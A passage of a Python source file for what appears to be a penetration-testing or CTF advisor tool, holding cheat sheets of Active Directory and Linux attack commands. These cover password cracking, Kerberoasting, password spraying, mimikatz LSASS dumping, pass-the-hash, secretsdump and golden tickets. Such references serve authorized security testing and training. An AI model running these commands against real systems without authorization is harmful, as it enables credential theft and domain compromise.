   3200 bcrypt, 13100 kerberoast TGS, 18200 asrep, 16500 JWT).
4. /etc/shadow:  unshadow passwd shadow > h ; john h.
5. Rules:  --rules=best64 (john) / -r rules/best64.rule (hashcat) for mutations.""",

    "hashid": """\
IDENTIFY A HASH
1. hashid '<hash>'   or   hash-identifier   or   nth '<hash>' (name-that-hash).
Quick tells:
  32 hex = MD5 (or NTLM)      40 hex = SHA1
  $1$ = md5crypt   $5$ = sha256crypt   $6$ = sha512crypt
  $2a$/$2b$ = bcrypt          $apr1$ = Apache md5 (htpasswd)
  {SSHA}/base64 = LDAP SSHA   :::  = NTLM dump (user:rid:LM:NT:::)
  three base64 parts dotted = JWT
Then crack with the matching mode -> `advise cracking`.""",

    "stego": """\
STEGANOGRAPHY / FILE FORENSICS (CTF misc + hidden creds)
1. file x ; exiftool x ; strings -n 6 x | less   (metadata + readable strings)
2. binwalk -e x   (carve embedded files) ; foremost x
3. steghide extract -sf x.jpg   (ask for passphrase; try blank or a found word)
4. zsteg x.png (PNG/BMP LSB) ; stegsnow (whitespace) ; outguess.
5. Audio: Audacity spectrogram. Zip: fcrackzip -D -u -p rockyou.txt x.zip.""",

    "impacket": """\
IMPACKET (Windows/AD swiss army)
1. Exec with creds/hash:
   impacket-psexec <d>/<u>:<p>@<ip>        (noisy, SYSTEM)
   impacket-wmiexec <d>/<u>:<p>@<ip>       (quieter)   -hashes :<NT> for PtH
2. Dump secrets:  impacket-secretsdump <d>/<u>:<p>@<ip>   (SAM + domain hashes)
3. Tickets:  impacket-GetUserSPNs (kerberoast), impacket-GetNPUsers (asrep) -> `advise kerberos`
4. SMB/relay:  impacket-smbserver share . ; impacket-ntlmrelayx.""",

    "ad": """\
ACTIVE DIRECTORY (big picture)
1. No creds:  enum users via `advise kerberos` (AS-REP), RID brute (nxc smb <ip> --rid-brute),
   null LDAP (`advise ldap`). Then password-spray: nxc smb <dc> -u users.txt -p 'Season2025!'.
2. Any creds -> map it:  `advise bloodhound`. Find the path to Domain Admin.
3. Kerberoast service accounts -> crack -> `advise kerberos`.
4. Creds/hash -> move:  evil-winrm / `advise impacket` / `advise pth`.
5. DA or DCSync right:  impacket-secretsdump -> krbtgt hash -> golden ticket.""",

    "kerberos": """\
KERBEROS ATTACKS (88)
1. AS-REP roast (users with no preauth):
   impacket-GetNPUsers <domain>/ -usersfile users.txt -no-pass -dc-ip <dc>
   crack: hashcat -m 18200 hash rockyou.txt
2. Kerberoast (any valid creds):
   impacket-GetUserSPNs <domain>/<u>:<p> -dc-ip <dc> -request
   crack: hashcat -m 13100 hash rockyou.txt
3. Clock skew error? sync:  sudo ntpdate <dc>  (or faketime).
4. Pass-the-ticket:  export KRB5CCNAME=ticket.ccache ; use -k -no-pass with impacket.""",

    "bloodhound": """\
BLOODHOUND (find the AD attack path)
1. Collect (with creds):
   nxc ldap <dc> -u <u> -p <p> --bloodhound --collection All -ns <dc_ip>
   or  bloodhound-python -u <u> -p <p> -d <domain> -ns <dc_ip> -c all
   or on Windows:  SharpHound.exe -c All
2. Import the .json/zip into BloodHound GUI.
3. Mark owned nodes, run "Shortest path to Domain Admins", read ACL edges
   (GenericAll, WriteDACL, AddMember, ForceChangePassword) -> abuse with impacket/powerview.""",

    "mimikatz": """\
MIMIKATZ (dump Windows creds — needs local admin/SYSTEM)
1. privilege::debug ; sekurlsa::logonpasswords   (plaintext + NTLM from LSASS)
2. lsadump::sam        (local SAM hashes)
3. lsadump::dcsync /user:krbtgt   (on a DC / with DCSync rights -> krbtgt hash)
4. sekurlsa::tickets /export   (harvest Kerberos tickets).
Offline alt: dump lsass (procdump -ma lsass.exe) then  pypykatz lsa minidump lsass.dmp.
Hashes -> `advise pth` / `advise cracking`.""",

    "pth": """\
PASS-THE-HASH / NTLM (use an NTLM hash without the password)
1. Spray/check:  nxc smb <ip> -u <user> -H <NThash>   ('Pwn3d!' = local admin)
2. Shell:  impacket-psexec/wmiexec <user>@<ip> -hashes :<NThash>
           evil-winrm -i <ip> -u <user> -H <NThash>
3. RDP:  xfreerdp /u:<user> /pth:<NThash> /v:<ip>
4. Overpass-the-hash -> get a Kerberos TGT from the NT hash (impacket-getTGT).""",

    "wordlists": """\
WORDLISTS (where they live on Kali)
passwords:  /usr/share/wordlists/rockyou.txt   (gunzip rockyou.txt.gz first)
dirs:       /usr/share/wordlists/dirb/common.txt
            /usr/share/seclists/Discovery/Web-Content/raft-medium-{words,directories}.txt
            /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
subdomains: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
usernames:  /usr/share/seclists/Usernames/top-usernames-shortlist.txt
No SecLists? install:  apt install seclists   (or reconx ships a small builtin dir list).""",
}


def _topic_list() -> str:
    return "ALL TOPICS (advise <name>)\n" + ", ".join(sorted(set(GUIDES)))


def lookup(keyword: str) -> str:
    k = keyword.lower().strip()
    if k in ("list", "topics", "help", "") or ALIASES.get(k) == "list":
        return _topic_list()
    topic = ALIASES.get(k)
    # CVE/software match from the banner table
    cve_hits = [note for sub, note in BANNER_CVES if k in sub or sub.split()[0] in k]
    out = []
    if topic and topic in GUIDES:
        out.append(GUIDES[topic])
    elif not cve_hits:
        # try substring against guide names
        for name, text in GUIDES.items():
            if k in name:
                out.append(text)
                break
    if cve_hits:
        out.append("KNOWN CVEs matching '%s':\n  - %s" % (keyword, "\n  - ".join(cve_hits)))
    if not out:
        out.append("No guide for '%s'.\n\n%s" % (keyword, _topic_list()))
    return "\n\n".join(out)


import re as _re
_CVE_RE = _re.compile(r"(CVE-\d{4}-\d{3,7})", _re.I)


def _colorize(text: str) -> str:
    """Title (cyan), numbered step markers (yellow), CVE tokens (red).
    A blank line is inserted before each numbered step for readability."""
    out = []
    for i, line in enumerate(text.splitlines()):
        # CVE tokens -> red, anywhere on the line
        line = _CVE_RE.sub(lambda m: ui.red(m.group(1)), line)
        is_step = bool(line[:2].strip().rstrip(".").isdigit())
        # breathing room before a new step / the CVE section
        if (is_step or line.startswith("KNOWN CVEs")) and out and out[-1] != "":
            out.append("")
        if i == 0 or line.startswith("KNOWN CVEs") or line.startswith("ALL TOPICS"):
            out.append(ui.cyan(line))
        elif is_step:
            n, _, rest = line.partition(".")
            out.append(ui.yellow(n + ".") + rest)
        else:
            out.append(line)
    return "\n".join(out)


def colored(keyword: str) -> str:
    """Colorized advisor output — use this anywhere we print to a terminal."""
    return _colorize(lookup(keyword))


def run(args):
    if not args:
        print("usage: python3 run.py advise <keyword>   (try: advise list)")
        print("topics:", ui.cyan(", ".join(sorted(set(GUIDES)))))
        return
    print(colored(" ".join(args)))
